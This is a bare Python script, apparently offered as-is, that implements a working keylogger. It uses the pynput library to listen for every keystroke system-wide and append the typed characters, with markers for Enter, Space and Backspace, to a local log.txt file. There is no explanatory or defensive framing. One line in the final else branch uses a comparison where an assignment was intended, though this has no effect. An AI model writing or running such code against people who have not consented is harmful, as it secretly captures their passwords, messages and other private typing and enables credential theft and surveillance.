from pynput.keyboard import Key, Listener

def on_press(key):
    keys = ""
    if hasattr(key,'char') and key.char is not None:
        keys = key.char
    else:
        if key == Key.enter:
            keys = "\n"
        elif key == Key.space:
            keys = " "
        elif key == Key.backspace:
            keys = "    [BACKSPACE]    "
        else:
             keys == ""
    
    with open("log.txt","a") as fh:
        fh.write(keys)

with Listener(on_press=on_press) as listener:
        listener.join()